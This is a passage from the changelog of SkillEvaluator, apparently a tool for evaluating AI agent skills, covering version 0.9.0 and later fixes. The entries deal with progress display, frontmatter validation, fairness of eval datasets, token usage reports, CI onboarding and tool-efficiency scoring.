  later one. Before, progress turned off with no notice, and the refused line
  was printed again with the next run's plan. After a refused table update,
  standard error printed both lines when the terminal then refused the line
  saying that the run continues. The view also no longer keeps its own copy of
  output the terminal still refuses when the run ends, such as the final
  table, and sends it with the next run on the same reporter, where it could
  erase the lines printed between the runs. A stream that keeps what the
  terminal refused, as standard error does, can still send it later, and a
  final table sent then can still erase those lines. A running stage's spinner
  in that view now moves on one frame with each redraw, at least once a second
  by default, instead of staying on its first frame. These follow the 0.9.0
  Fixed entry that starts "The interactive Tier 3 progress view
  (`--progress rich`, or `auto` in a terminal) now keeps one height".
- All-tier CI now says when a skill's frontmatter stops the Tier 2 comparison
  catalog, and names every such skill. When the configured skill roots hold
  more than one skill, CI builds the catalog from all of them, including skills
  that did not change. One `SKILL.md` among them whose frontmatter is not a
  valid YAML mapping with a non-empty string `name` and `description` stops it
  before any embedding request, and Tier 2 then checks no skill and is
  incomplete. This includes a value that is not a string, such as
  `name: 2048`, `name: yes`, or `description: [Draft]`, which Tier 2 commands
  such as `similarity-check` converted to text before 0.9.0. With one skill
  there is no catalog, and such frontmatter does not stop Tier 2. The Tier 2
  reason pointed at provider and embedding configuration; it now says that a
  skill's frontmatter is the cause, and the retained catalog log under
  `tier2/catalog/diagnostics/` names every such skill by its path in the
  repository. Quote such a value, as in `name: "2048"`. A `SKILL.md` that is
  not valid UTF-8, such as one saved as UTF-16 or as Windows-1252 with an
  accented letter, stops the catalog with the same reason and is named the same
  way; save it as UTF-8. Frontmatter over a structure or length limit in any
  skill still gets the reason that points at provider and embedding
  configuration, and the log then names no skill, not even one whose
  frontmatter is invalid.

- Template cases from `create-eval-dataset` no longer quote a skill
  description that names one of the skill's scripts without running it, such
  as "Checks release manifests with review.py and reports blockers", in the
  expected output and the assertion about the outcome. The no-skill baseline
  does not have the script. The graded text is now the generic outcome; the
  prompt still quotes the description. The autopilot starter case uses this
  outcome text when it has no LLM reply, or when it replaces LLM-written
  graded text that uses the skill; other LLM-written text that names a script
  is kept.
- When a template prompt would call a `SKILL.md` in the skill's description
  `my SKILL.md` and the skill's name, "the `<name>` skill's" or "the
  installed skill's" comes right before any `SKILL.md` in it, template cases
  now get the generic task "handle a typical request" and generic graded
  text, as for a description that names `<name>/SKILL.md`. This covers
  "Reads release-review's `SKILL.md`", "Follows the release-review skill's
  `SKILL.md`" and "Reads `SKILL.md`, then validates release-review's
  `SKILL.md` frontmatter". Before, the prompt and the graded text quoted a
  garbled task such as "reads release-review's my `SKILL.md`". A description
  whose `SKILL.md` is not renamed, such as "Validates release-review's
  `SKILL.md` frontmatter", is quoted as before. Generic wording comes first,
  as in `tier3 validate`: for a skill named read or own, "read `SKILL.md`"
  and "its own `SKILL.md`" are renamed as for any other skill.

- Tier 1 quality no longer deducts 5 Correctness points, or reports
  `SKILL_SPEC recommended field missing: 'version'`, when a skill has no root
  `version` field. The version check reads only the optional
  `metadata.version`, so a skill with that field or with no version scores
  1.75 points higher; the bundled `text-analyzer` example now scores 86.2
  instead of 84.5.

- Tier 3 `evals/config.yml` loading rejects a repeated key (also inside a YAML
  merge source) or a cyclic merge instead of keeping the last value, applies
  the shared YAML size and nesting limits, and reports a non-string key such
  as `yes:` or a non-UTF-8 file as a config error instead of crashing
  `validate`. Checks before the Harbor run now read the file as the run does,
  rejecting a symlink (even a broken one), a hard link, a FIFO, a file over
  4 MiB or a symlinked `evals/` directory, and a YAML error no longer repeats
  the source line.
- `validate path/to/SKILL.md` and `validate path/to/workflow-rules.mdc` now
  validate the folder that holds the file, as passing the folder does, so a
  file inside a symlinked folder is now refused unless `--no-dedup` is passed,
  as that folder is. Before, Tier 1 and Tier 2 received the file itself:
  `schema`, `version` and `quality` failed with `No skills found` for a skill,
  and `schema` with `No workflow directories found` for a workflow; a run
  narrowed with `--checks` could pass without scanning the skill's other files;
  and a run from inside the skill wrote its reports into it. Tier 3 also
  received a `workflow-rules.mdc` file itself; it now receives the workflow
  folder, as it already did for a `SKILL.md`. With `--no-dedup`, this also holds
  when the file is a symlink to a file with another name.
- The Tier 1 SkillSpector missing-reference check no longer reads a bold or
  italic label such as `**Note:**`, `*Tip:*` or `**Step 1:**`, or a `$` shell
  prompt such as `$ python run.py`, as a wildcard for every file left out of
  the scan, which kept such a line `INCOMPLETE` whenever anything, even `.git`,
  was left out. A wildcard elsewhere in the line, or a label inside code, still
  counts. So do such a label and `$` on a line with a space or shell delimiter
  between two of the same quote or after a backslash, as written or decoded,
  such as `setup' 'helper.sh` or `setup\ h*.sh`, where a shell may join words
  that the check reads apart. With `validate --workers` above 1, a skill of a
  folder that is also a plugin is judged against the folder, as with one
  worker, so a line naming a file elsewhere in the folder keeps it
  `INCOMPLETE`. An `--llm-verify` downgrade no longer drops the accepted
  missing-reference warning, or the error that says why a scan is
  `INCOMPLETE`. A severity override from `--policy` or `--profile` no longer
  drops that error either.

- With `--progress rich` when standard error is not a terminal, such as when
  it is redirected to a file or piped to another program, the Tier 3 progress
  table now ends its last line. Before, the next output, such as a log line,
  the shell prompt, or the line saying that progress stopped after a drawing
  error, was printed on the same line as the table's bottom border. Output to
  a terminal is unchanged.

- The Tier 3 "How to improve" list now finds the failed attempts of a case
  whose trial directory names do not start with its case ID: a native or NeMo
  Gym task whose `[metadata] entry_id` differs from its directory, or a case
  ID longer than the 32 characters Harbor keeps in a trial name. Before, such a
  case's run error said only "1 attempt(s) never produced a score", with no
  cause and no evidence file, and a failed judge got the generic run error
  advice instead of the judge remedy. Each attempt's case is now the
  `entry_id` the collector recorded in its `failure.json` or `reward.json`,
  as for token usage. The case rows rebuilt for a failed arm use the same
  case instead of the task directory, and the live case grid during a run
  counts a long-named case's attempts in its own row instead of a second row
  with the cut name.

- With `--progress rich` and `TTY_INTERACTIVE=1` when standard error is not a
  terminal, the Tier 3 progress table is now drawn once, when the run ends, as
  it is without `TTY_INTERACTIVE`. Before, a copy of the table was also
  printed under each plan line that changed during the run, and the next plan
  line or table started on the same line as that copy's bottom border. Output
  to a terminal is unchanged.
- Tier 3 security finding evidence and saved judge evidence mask the
  credential in more command forms (`auth=` call values, `sed` replacements,
  `_` long flags, quoted or `--` config keys, values in escaped single quotes
  or quoted with the `'"'"'` idiom, a name after an escaped line break), also
  in text escaped twice; a value-less credential flag no longer hides the next
  command's password, and shell `apply_patch` evidence is masked before its
  400-character cut. The Tier 3 live evaluation guide lists the exact forms.

## 0.9.0 - 2026-11-13

### Fixed

- Tier 3 dataset fairness validation checks the skill's own identities and
  nested judge expectations, recognizes required reads after negated actions,
  and bounds diagnostics and repeated-negation work. Template prompts avoid
  requiring bundled scripts; upgrade guidance explains strict CI preflight
  failures for older datasets that grade skill use.

### Added

- Dataset fairness validation checks the evaluated skill's own names and nested
  graded text, distinguishes negated reads from required reads, and bounds
  warning excerpts and repeated-match scanning. Common Unicode, Markdown and
  script references are checked too; generated prompts avoid skill scripts.
  Older datasets may need outcome-only wording to pass strict CI preflight.

- Classify explicit `SKILL.md` ownership contacts (`metadata.pic` and
  `metadata.email`) as `PII.ownership_emails`, still HIGH by default. Add
  `--policy` to `tier1` and `tier1 validate` so operators can permit reviewed
  ownership metadata without allowing ordinary email occurrences.
- Retain bounded SkillSpector completeness diagnostics in JSON reports and
  show file/line, phase, and reason in incomplete-scan errors. Preserve details
  across scan stages, folder aggregation, and policy application.

- Add an `error_handling` section to the `--quality-config` file for
  Reliability's three error-handling rules: the `SKILL.md` mention check and
  the `scripts` and `lib` code checks. Each sets `points`, `message`,
  `suggestion`, and its `terms` or `markers`; `points: 0` turns a rule off.
  The section is optional and merges with the packaged values. A custom file
  may now also omit `expected_headers`, which then falls back to the packaged
  heading list; a list you set still replaces it and `[]` still turns heading
  checks off. Without a
  custom file, scores and findings are unchanged. The packaged
  `quality_config` digest changes once, because `quality-default.yaml` gained
  the section. A custom file's digest covers only the rules that file sets, so
  existing custom files keep their digests and a digest changes only when the
  file's rules change.
- Tier 3 reports show token usage per case, per agent and over all agents, as
  a measurement that is not scored. The JSON payload gains `token_usage`;
  `BENCHMARK.md` gains a **Token Usage** section; the Markdown report, the HTML
  report (under Measured Agent Resources), `validate --verbose` and
  `tier3 evaluate --verbose` show the same numbers. Cached tokens are part of
  the prompt and are not added again. Attempts that failed before scoring count
  as usage. Missing counters leave a partial total and are never estimated.
  The with-skill change needs complete counts for the same attempts in both
  arms, and both arms must have succeeded. Token usage never displaces score
  evidence: it joins the report payload last, and its case rows, then its sums,
  are left out, with a note, when the payload would pass its size or node
  limits, also after the run's next steps, `tier3 evaluate`'s case findings and
  `validate`'s applicability fields join it. A baseline that did not run is
  shown as not run, and a reused baseline's tokens are marked as used in the
  run it came from.

- Capability-gated CI onboarding for protected Tier 1 `--llm`/SkillSpector
  checks, independent Tier 3 gateway/judge settings and native agent models.
  Combined reports retain source-bound `BENCHMARK.md` cards for every outcome;
  GitHub can optionally propose eligible cards through a separate trusted
  benchmark-update PR. Tier 2/3 remain advisory for CI. Retained JSON preserves
  Tier 1 required-check and unscanned-content scope for publication decisions.
  The repository's own candidate CI selects Build for Tier 1/2 and separate
  gateway-backed Claude Code/Codex models for Tier 3, without changing upstream
  provider defaults. With the default `scan-mode: auto`, a merge request or
  same-repository pull request that changes no file under a configured skill
  root skips the paid jobs (LLM-enriched Tier 1, Tier 2 and Tier 3): the keyless
  scan remains the Tier 1 gate and reports list Tier 2 and Tier 3 as skipped.
  GitHub fork PRs never run the paid tiers and keep their existing Tier 2/3
  reason. Setup guidance explains when provider configuration is exercised and
  how to request an eligible all-skill check before merging.
  When tiers run, GitLab keyless and native selectors both include changed
  setup gitlinks despite committed submodule ignore settings.

- HTML, Markdown, and terminal findings show recorded LLM verification verdicts,
  confidence, and reasoning, with an explanation of retained or downgraded severity.
  Medium-confidence false positives and uncertain verdicts retain existing gates.
  Repeated occurrences with the same verification decision remain grouped in HTML.

- A reproducible public terminal starter runs the released CLI against the
  bundled text-analyzer skill, checks real script/report output and a seeded
  quality regression, and retains an editable task, fixture and run receipt.
  The walkthrough connects setup, interpretation, live-evaluation prerequisites,
  troubleshooting and adaptation; contributor guidance clarifies environment
  setup, example verification and the existing DCO policy.

- Tier 3 datasets can declare deterministic behavior checks for script invocation and success, workspace files, and final-response text.

- Tier 3 `evaluate --compare-to RUN` and read-only `compare-versions` compare
  compatible retained skill versions, report paired per-agent deltas and
  regressions, and keep version comparisons separate from no-skill Skill Lift.

- Add opt-in `tier3 interact` experiments for two or more skills. The command
  uses one reviewed task suite and a fixed attempt budget to compare baseline,
  individual, and combined performance. It reports the departure from additive
  gains and retains source identities and trial evidence. Invalid inputs exit
  with code 2. Incomplete or incomparable experiments and output I/O failures
  exit with code 1. Configuration failures identify their arm, trial progress
  uses stderr, and output roots honor `SKILLEVALUATOR_RESULTS_DIR` with canonical
  paths. Documentation describes trial noise and sequential configuration order.

- Read-only Tier 3 `history` lists retained Skill Lift runs chronologically,
  separates incompatible configurations into segments, preserves unavailable
  lift as missing, and exports JSON, CSV, or Markdown summaries.

- Tier 3 `evaluate --reuse-baseline RUN` reuses compatible retained fresh
  without-skill evidence, preserving lift calculations and baseline provenance.
  `latest` searches completed runs and falls back to a fresh baseline when needed.

- `tier3 validate-grader` qualifies the shipped verifier against independent
  versioned labels, with offline suite checks, repeated-grading statistics,
  provenance, optional rate gates and a bundled public reference suite.

- JSON reports record the SkillEvaluator `version` that wrote them, the
  `target_path` (the absolute path or Git remote URL from `validate`, the path
  as given from `tier1` and `tier2`, and `null` from single-check commands such
  as `security-scan`), and `top_issues`, the grouped issue rows across every
  tier that the HTML report data carries, without their page anchors. Each
  `gating.tiers` entry adds `validator_policies`, which says for each check
  whether it gates the exit code; the tier's `blocking` is `true` when any one
  of them does. The keys are additive, and existing keys keep their shape.
  Local skill aliases such as `.` retain the folder name in `skills`, and
  native Tier 3 CI reports retain their single skill identity. Published CI
  JSON omits absolute host `target_path` values.

- Import production trace exports into redacted review candidates with
  `tier3 import-traces`, then promote only explicitly human-reviewed expectations
  and replay fixtures with `tier3 accept-traces`.

- Tier 3 evaluations support token, judge-call, attempt, and priced-cost budgets.

- `--tolerate-baseline-timeouts` (and `harbor.tolerate_baseline_timeouts` in
  `evals/config.yml`) keeps a Tier 3 agent scored on its clean with-skill arm
  when its only baseline failures are attempts that hit the agent execution
  timeout while the agent was still producing output. By default one such
  attempt still fails the agent and the whole run. The option needs both arms
  run in the same run (not a `--reuse-baseline` baseline), standard dimension
  grading, every other agent completed (at least one with both arms) and no
  other launch errors; attempts a cost limit left `not_run` are not counted as
  missing. It refuses a timeout whose logs show a known provider overload,
  rate limit, quota or authentication error, and it does not cover native
  multi-step tasks. The baseline condition stays
  `failed`, baseline scores and Skill Lift are not reported for that agent, the
  run's best agent, overall score and verdict come from the agents with a
  complete baseline, reports name the tolerated agent in a "Baseline
  incomplete" note, the run lists a warning, and the run is still not complete
  publication evidence.

- Tier 3 reports list up to three run-level **Next steps** under the per-case
  fixes in the terminal, `report.html` and the Markdown report: re-run an
  incomplete run, add attempts for inconsistent cases, add cases or negative
  controls, or compare agents and models. Each step names its target
  (evaluation, dataset or agent), the observed problem and evidence, the action,
  and the check that would show improvement. Steps about agents or models are
  marked as hypotheses to test, steps from incomplete runs as limited, and none
  suggest removing cases or loosening expectations. The rules need no LLM; the
  Tier 3 payload carries them as `next_steps`.

- Document per-agent Tier 3 `findings.json` artifacts and distinguish advisory
  metric severity from dimension verdicts; include severity thresholds in the
  artifact and a muted CLI legend without changing scores or thresholds.

- `tier3 import-metrics` accepts versioned, normalized per-case custom scores
  from external evaluations and writes clearly labeled JSON/Markdown reports.
  Imports validate identities, metric metadata and values, retain declared
  provenance and source hashes, and compute custom lift only on matched
  case/attempt pairs, without assigning standard scores or claiming execution.

- Tier 2 context deduplication and `--llm-verify` name the model that
  answered. On the native Claude API, a server-side fallback model can answer
  in place of a configured Claude 5.5 or later model. A duplicate finding
  records the model that gave its verdict as `llm_model_used`, with
  `llm_provider`, in its metadata, and the Tier 2 `llm_analysis` object adds
  `models_used`, every model that gave a cluster's verdict.
  `llm_analysis.model` stays the configured model, and an `llm_refused`
  finding still names the configured model as `llm_model`. Each finding that
  gets an `--llm-verify` verdict records `llm_provider` and `llm_model_used`
  as well, including a verdict kept from a reply cut off at the output-token
  limit. A model name that is not a plain identifier, such as a URL or a key,
  reads `unresolved`.

- Show per-agent evidence volume next to Tier 3 scores: distinct cases, planned
  and scored attempts, execution and judge failures, and per-arm counts when a
  baseline ran. Flag limited case coverage or incomplete attempt coverage;
  distinguish uniform from early-stopped attempts, and retain case counts from
  legacy summaries where available.

- Report dataset sufficiency as sufficient or provisional using distinct-case,
  negative-case, Wilson interval, and paired-case coverage requirements. Show
  the dataset-size status in evaluation, validation, HTML, and BENCHMARK output;
  validation coverage notes remain informational.
- Experimental `hermes` Tier 3 agent for Docker and native NVIDIA Build routing,
  pinned to Hermes v2026.9.24. Includes isolated skill staging, ATIF trajectories,
  activation evidence, token accounting and retained execution diagnostics.
  Other providers/environments fail early; existing agent defaults are unchanged.
- Tier 3 generation provenance distinguishes LLM, requested-template, and
  template-fallback datasets, marks trace refinement and autopilot generation,
  and displays the source and review state in terminal, HTML, and BENCHMARK
  reports. Run payloads retain the generation record with shortened input hashes.

- `create-eval-dataset --grounding` selects skill, author-intent, or trace
  grounding. Generated datasets record relative input provenance and review
  flags for observed answers that differ from authored expectations and
  authored behavior steps omitted by refinement output.

- `tier3 validate` reports informational dataset coverage counts and concrete
  gaps in text and JSON. Generated one-case starters now explain their limits
  and point authors to full dataset generation and coverage validation.

- Collection similarity reports selected, indexed and skipped manifests with bounded
  exclusion reasons. Malformed selected manifests now make the scan incomplete and
  block catalog writes. A standalone synthetic scale benchmark records limits and
  stage measurements without provider requests. Reused Python registries now
  replace the complete selection on successful builds and preserve committed
  entries, vector dimensions and coverage together on failure; callers that
  relied on undocumented merging must pass their complete intended selection.

- Document an additive qualitative assessment review worksheet with bounded
  evidence from real successful, failed-setup and invalid-judge runs. Preserve
  numeric grading and identify the separate decisions needed for scoreless support.
  Pin the public calculator input to the historical repository revision used by
  the run, preserving its original hash and evidence pointers after migration.

- `skillevaluator tier3 migrate-dataset` previews lossless legacy conversions and
  writes only to an explicit new JSON/YAML destination. Authored routing, case
  IDs, fixture selectors, and extension metadata are preserved. The five bundled
  reference datasets now use the preferred object format; legacy reading remains
  supported.

- Tier 3 reports show per-case expectation inventories with explicit met,
  unmet, unchecked, unscored and inapplicable judgments, evidence and next
  diagnostic steps for executed conditions. Behavior judges can abstain when
  evidence is missing; partial results preserve every original requirement
  without presenting missing judgments as verified skill defects. Unexpected
  judge errors retain that inventory; intentionally skipped arms add no attempts.
- Repeatable Tier 3 activation-validation recipe and offline acceptance suite.
  Canonical trials separate expected target-skill use, trusted observed use or
  unknown traces, task correctness, workflow diagnostics, resources and retained
  evidence links. Fallback multi-step rows retain scoped observations without
  claiming complete logical-trial activation or changing numeric grading.
  Explicit `should_trigger` precedence is preserved, and standard baselines
  retain trusted trajectory observations independently of null/N/A skill scores.
  Primary skill identities match case-insensitively; accepted alternate use remains
  optional, including the legacy alternate field, without changing numeric grades.
  Unrendered activation diagnostics remain in canonical exports without consuming
  HTML overview or failure-reason preview budgets.
- The Tier 1 reusable workflow accepts `enforcement-mode: strict|advisory`
  (default `strict`). Opt-in `advisory` keeps complete policy/score failures
  non-blocking while retaining failed verdicts and reports and emitting a
  workflow warning.
  Configuration, scanner completeness, evidence, and runtime failures still
  block. Advisory mode requires supporting workflow and scanner image pins;
  the released 0.8.0 bundle does not accept this input.

- Run SkillEvaluator's own `skills/` through the pinned three-tier GitHub
  callers, retaining Tier 1 as required and Tier 2/3 as advisory. A separate
  consumer feedback listener preserves the reusable publisher's public path;
  onboarding and status recognize this filename collision without replacing
  reusable workflow definitions. Automatic comments activate after the
  listener reaches the default branch.
  Document independent chat, judge and agent model settings and model-availability
  troubleshooting for provider-backed CI.
- `skills/skillevaluator/` is an agent skill for operating SkillEvaluator: it
  routes requests to the right tier, readiness check, dataset, report, or CI
  command, and ships Tier 3 evaluation cases for itself. A test keeps every
  command and option it documents in sync with the CLI. The new "Evaluate from
  Your Agent" docs page shows how to install it in Codex, Claude Code, OpenCode,
  OpenClaw, and other skill-aware agents.

- Opt-in three-tier GitHub and GitLab CI entrypoints with required Tier 1,
  advisory Tier 2 and paired Tier 3, Docker and native local execution, pinned
  local agent bootstrap, retained aggregate/native reports, and trusted default-branch
  feedback. Candidate templates require a capability-bearing release descriptor;
  released Tier 1 bundles and workflows remain unchanged. Incomplete runs retain
  redacted startup diagnostics. Interrupted Tier 1 selections cannot pass on
  partial results; advisory tiers preserve their failed or incomplete status.
  GitLab callers quote variable values, use literal job timeouts
  compatible with GitLab 17.8, and safely select changes in runner-owned checkouts.
  GitLab before 18.4 uses a separate read-only admission credential; feedback
  initiation is advisory so first-install reporting does not change the tier gate.
  Same-project feedback uses the short-lived job-token trigger API and verifies
  the server-bound upstream pipeline and source job, preserving protected-branch
  and deployment permissions. Its persisted GraphQL MR association supports
  GitLab 17.x without requiring the newer pipeline/MR REST endpoint. Publisher
  failures include a trusted check location and finite diagnostic category.

- Private plugin helpers recognize native OpenClaw manifests
  (`openclaw.plugin.json`) after the existing manifest formats. `id` is the
  plugin identity and `configSchema` must be an object. Only the `skills` roots
  the manifest declares are members, searched recursively without implicit
  `skills/` or hidden and `node_modules` children. `package.json#openclaw`
  entrypoints are boundary-checked without being imported or run. Every native
  manifest keeps an unsupported OpenClaw runtime row, so portable skill
  results never certify tools, hooks, channels, providers or services. Inline
  `mcpServers` follow OpenClaw's transport, SSE default and verbatim-URL rules;
  disabled TLS verification and literal enterprise secrets are blocking.
  Runtime preparation never copies the plugin root as a member, never starts
  stdio servers whose plugin-root working directory cannot be kept, records
  unapplied host options as incomplete, and keeps host metadata out of staged
  manifests. Native Claude Code staging copies only the declared member
  skills, never the plugin tree, so Claude Code's default skill, command,
  agent, hook and `bin/` locations stay unloaded.
  `scripts/ci/smoke_openclaw_plugins.py` repeats these checks against real
  plugin sources without executing plugin code.

- Simplify repository CI onboarding around quality and security checks with
  no model key required,
  keeping optional LLM checks and hosted feedback separate. Preserve opt-in
  all-tier setup and report contracts in an Advanced CI reference.

- When the RAGAS goal scorer judges `goal_accuracy`, `judge_attempts.json`
  now saves each request it sends and the judge's reply, so a RAGAS score can
  be audited like the prompt judges' scores. Each request is a `ragas` entry
  with status `replied`, or `error` with the HTTP status and body or the
  reason the reply was not received, before the entry that holds the score or
  the problem. The prompts and replies are redacted and shortened like the
  other judge evidence. A failure while saving this evidence is only logged
  and never changes a score. The request entries do not count toward
  `--max-judge-calls`; the entry with the score or the problem is the one
  counted RAGAS call, as before.

### Changed

- A `PII.emails` severity override in `--policy` no longer applies to the
  `metadata.pic` and `metadata.email` contacts in a skill's own `SKILL.md`. They
  now report as `PII.ownership_emails`, HIGH by default, so a run that passed
  through that override fails until the policy also sets `PII.ownership_emails`.

- Remove `skillevaluator.quality_config.quality_config_provenance(path, config)`.
  Use `load_quality_config_with_provenance(path)` instead: it loads the config
  and returns `(config, provenance)`, and its digest covers only the rules a
  custom file sets. The report's `quality_config` field keeps its shape.
- Upgrade the Tier 3 backend to Harbor 0.25.0. Align supported sandbox
  constructor options with the release while reserving automatic mounts and
  host Compose environment forwarding for evaluator policy. Preserve local
  agent, verifier, and artifact evidence under Harbor's new mount checks, and
  retain explicit Codex gateway URLs, credential aliases, and full model identifiers.

- Tier 1 labels the `SKILL.md` token count as an estimate (characters / 4) in
  the Large skill finding, the HTML report and the docs, and adds
  `metrics.estimated_tokens` and `metrics.estimate_method` to the quality JSON.
  `metrics.total_tokens` keeps the same value and scoring is unchanged.

- Tier 1 skill-type detection and the script-based checks recognise Node scripts
  (`.mjs`, `.cjs`, `.js`) under `scripts/` and `tools/`, so a Node-script skill
  is no longer typed guide-only. A skill whose scripts are all Node scripts is not
  asked for a `run_script` call; one that also bundles Python or shell scripts
  keeps the check. Script lint still parses Python only and reports how many Node
  scripts it did not lint. The rubric judge also receives Node scripts and files
  from `tools/`. Scores of Node-script skills can change because they now get the
  script-based checks.

- Name Skill Lift as the headline comparison and label pass@k differences as
  supporting reliability across reports and terminal output.

- A scored Tier 3 attempt now fails when `goal_accuracy` or security is below
  1.0, even if its Overall score meets the pass threshold. N/A or unscored
  metrics preserve the existing verdict behavior; missed behavior-check steps
  are warnings. A with-skill required-check failure fails the quality verdict,
  while no-skill failures do not. Reports show required-check, goals-met,
  and security-clean counts for both arms, plus failed-case reasons.

- HTML and `BENCHMARK.md` reports explain each Tier 3 dimension in plain
  language with its evidence source and whether the run has a no-skill baseline
  for it. Dimensions that could not be scored or do not apply stay listed with
  the reason instead of disappearing or reading `Not available`, and baseline-only
  cards show the baseline score. A short key in both reports separates the
  verdict, dimension and overall scores, BENCHMARK Uplift, published Skill Lift,
  pass@k, the Tier 1
  Quality Score, and publication eligibility.

- Write Tier 3 accuracy deductions as plain-language reasons, identify findings
  without trajectory evidence, and include expected/observed text only when
  both values are recorded.

- Tier 3 LLM suggestions and insight recommendations now keep only evidence
  references the run recorded (cited references that don't resolve are
  dropped rather than shown as evidence) and keep one copy of a repeated
  suggestion. Insight recommendations that restate a deterministic one, or
  that loosen, relax, or lower an expectation, assertion, ground truth, or
  pass threshold, are dropped. Both prompts ask for distinct actions and
  label untested causes, such as switching to a different model, as
  hypotheses or experiments.
- Tier 3 reports missing skill runtime dependencies as environment problems,
  with declaration and custom Dockerfile guidance. Unrecovered environment
  failures leave the trial UNSCORED instead of reducing the skill's score;
  recovered environment failures carry no deduction.

- Document per-arm Tier 3 dimension applicability and test how N/A baseline
  metrics are handled in Overall scores and Skill Lift comparisons.
- Run GitLab Tier 2 without Docker-in-Docker while keeping TLS-protected Docker
  for Tier 3. Both native tiers retain shared caller timeout and runner-tag
  overrides, advisory outcomes, and aggregate artifacts; local mode still
  disables the Tier 3 Docker service.
- Align terminal grade and lift colors across compact, full, and direct Tier 3
  reports; displayed zero lift is neutral. Narrow terminals stack complete
  condition score/bar groups. Full-report Details retain successful quality and
  lift evidence without opening every success panel. Artifact footers show the
  emitted filenames, with links only on capable interactive terminals.

- Compact validation now writes durable tier/check starts, stage changes and
  measured milestones to stderr in CI, with deduplicated events and a heartbeat
  after 60 seconds without progress. Final report panels remain on stdout.

- Align final terminal and HTML command outcomes: Passed required checks,
  Changes required, or Incomplete. Keep publication eligibility and Best agent
  score separate. Tier counts exclude explicit N/A checks from execution;
  Tier 3 trial summaries use recorded condition counters before retained rows.

- Embed the verified Chart.js 4.5.1 runtime and its MIT notices in Tier 3 HTML
  reports so charts work offline without CDN or source-map requests. Charts
  include accessible descriptions, links to data tables and visible fallbacks
  when canvas initialization is unavailable; Tier 1 reports omit chart assets.

- Separate HTML Tier 2 evidence into within-skill and across-skill comparisons,
  with recorded completion, duplicate, affected-path, and catalog counts. Keep
  skipped or unavailable comparisons distinct from completed zero-match scans.
  Link every recorded Harbor job in HTML, terminal, and Markdown reports and
  disclose recorded scanner, evaluator, model, dataset, and source provenance.

- Give HTML summaries, tier tiles, KPI labels and values, findings, evidence
  tables and all six Tier 3 views more reading room. Use relaxed body line
  spacing and wrap Tier 3 navigation on narrow screens in both themes.

- Keep HTML tier navigation synchronized across sidebar, tiles and a mobile
  sticky bar, including absent tiers in comprehensive reports. Add accessible
  keyboard navigation for Tier 3 and agent tabs, a System/Light/Dark preference,
  complete expanded evidence, and readable no-JavaScript/print views. Keep
  required and advisory summary reasons distinct within mixed tiers and focus
  direct agent links on their named panels.

- Compact all-tier CI PR and MR feedback into one summary table with a row per
  skill, one-line tier statuses and issue counts, and one combined **Report**
  link per skill. Incomplete or missing evidence keeps issue counts unknown;
  detailed aggregate and native reports remain in the authenticated artifact.

- Make Tier 1 the only gate in opt-in all-tier GitHub and GitLab CI. Tier 2 and
  Tier 3 retain failed and incomplete advisory outcomes and native reports.
  Deprecate and ignore onboarding's `--tier3-required`, GitHub's
  `tier3-required` input and GitLab's `SKILL_EVAL_TIER3_REQUIRED` variable;
  none can make Tier 3 block CI. Standalone validation and benchmark
  publication policies are unchanged.

- Standalone `create-eval-dataset` and `DatasetOptions` now default to `auto`
  grounding: substantive author guidance beyond headings first, then usable
  matching retained trajectories from completed skill-scoped runs. Missing input
  fails before provider access, collection, or writes; existing skill-only scripts must pass
  `--grounding skill`, even with `--no-llm`. Auto trace selection preserves
  authored cases and flags unmatched coverage and observed answers for review;
  retained identity and trace files are checked before reading, and legacy
  `cases` wrappers retain root metadata when converted to `evals`.
  Provenance records the effective grounding and retained source hashes; auto
  trace refinement records template fallback and a safe reason when its LLM
  operation is unavailable or fails, preserving authored expectations and review
  state.
  Auto leaves existing datasets unchanged without `--force` or `--refine`,
  including when matching traces exist; explicit trace grounding still opts into
  in-place refinement. When auto selects traces, answer proposals that describe
  skill use leave the inferred expected outcome empty for independent authoring
  and review;
  existing authored expectations are retained. Recovery guidance and examples name
  usable author inputs, retained-results refinement, and explicit skill-only opt-in. Explicit grounding
  modes remain available. Unattended autopilot keeps its skill-grounded one-case
  starter behavior.

- Give staged Tier 3 main images a fixed liveness healthcheck so Docker Compose
  2 can wait for readiness while authored image healthchecks remain suppressed.
  Keep custom service healthchecks and their readiness dependencies intact.

- Generated eval datasets no longer grade skill use. Template cases from
  `create-eval-dataset`, and the one starter case that `validate`, `tier3` and
  `tier3 evaluate --autopilot` write when no dataset exists, asserted that the
  agent read `SKILL.md`, ran the skill's script, or used or identified the
  skill. The no-skill baseline is graded on the same expected output and
  assertions and could not meet them, so its `behavior_check`, `accuracy` and
  `goal_accuracy` scores dropped and lift was inflated. Template cases now
  describe only the task outcome, and do not quote a skill description that
  names the skill or its script; a template prompt calls a `SKILL.md` named in
  the description `my SKILL.md`. The LLM generation and `--refine` prompts ask
  for outcome checks, and template `--refine` no longer turns reads or runs of
  `SKILL.md`, the skill directory or the skill's scripts into behaviors. The
  autopilot starter case leaves out LLM or `EVAL.md` text that grades skill
  use, and `create-eval-dataset` prints a warning for each generated case that
  still grades it. The starter case from `init-custom-grader` and `init-harbor-task`
  asserts the task outcome instead of "using the relevant skill workflow". The
  negative template case is unchanged. `tier3 validate` now warns when a
  prompt points at the skill's files or an expected output or assertion grades
  skill use, including runs of the skill's own scripts. The warning fails
  `--strict` and the strict dataset check that all-tier CI runs before its
  advisory Tier 3 step; it never blocks a local run or autopilot. On newly
  generated datasets, baseline scores rise and lift falls; existing datasets
  are not rewritten.

- Tier 3 tool efficiency counts writing, editing and patching files, scoped
  native searches and listings (`Grep`, `Glob`, `LS`, OpenCode `list`, Codex
  `list_dir` and `grep_files`) and MCP tools named `mcp__server__tool` (Claude
  Code) as productive. An MCP filesystem search or listing whose `path` or
  `dir_path` is `/` is a root search and counts as waste. Most of these
  counted as wasted before, so a with-skill trial that read the skill, edited
  four files and ran the tests scored tool efficiency 0.33. Codex and OpenCode
  MCP calls, which are recorded under the bare tool name or as `server_tool`,
  are not recognized as MCP calls yet. Codex names with a namespace, such as
  `functions.apply_patch`, are classified by the bare name. Planning and
  bookkeeping calls (`TodoWrite`, `update_plan`, `TaskCreate` and
  `TaskUpdate`, background-shell polling such as `BashOutput`, and sub-agent
  calls) are left out of the score, and the reason says how many were not
  counted. A trial with only such calls scores 0.0, so a trial whose only
  calls were `BashOutput` or `KillShell` drops from 1.0 to 0.0. Polling a
  background shell no longer counts as running a command, while a command
  typed into a Codex `write_stdin` session or run by `Monitor` is classified
  like any other command. Help, version and install words are matched in
  commands only, so a file path or patch text that mentions `pip install` is
  not waste. Efficiency scores rise for write-, edit-, patch-, search- and
  MCP-heavy runs. Root searches in commands recorded as an argument list, such
  as Codex `["bash", "-lc", "find / -name x"]`, now count as waste, and so do
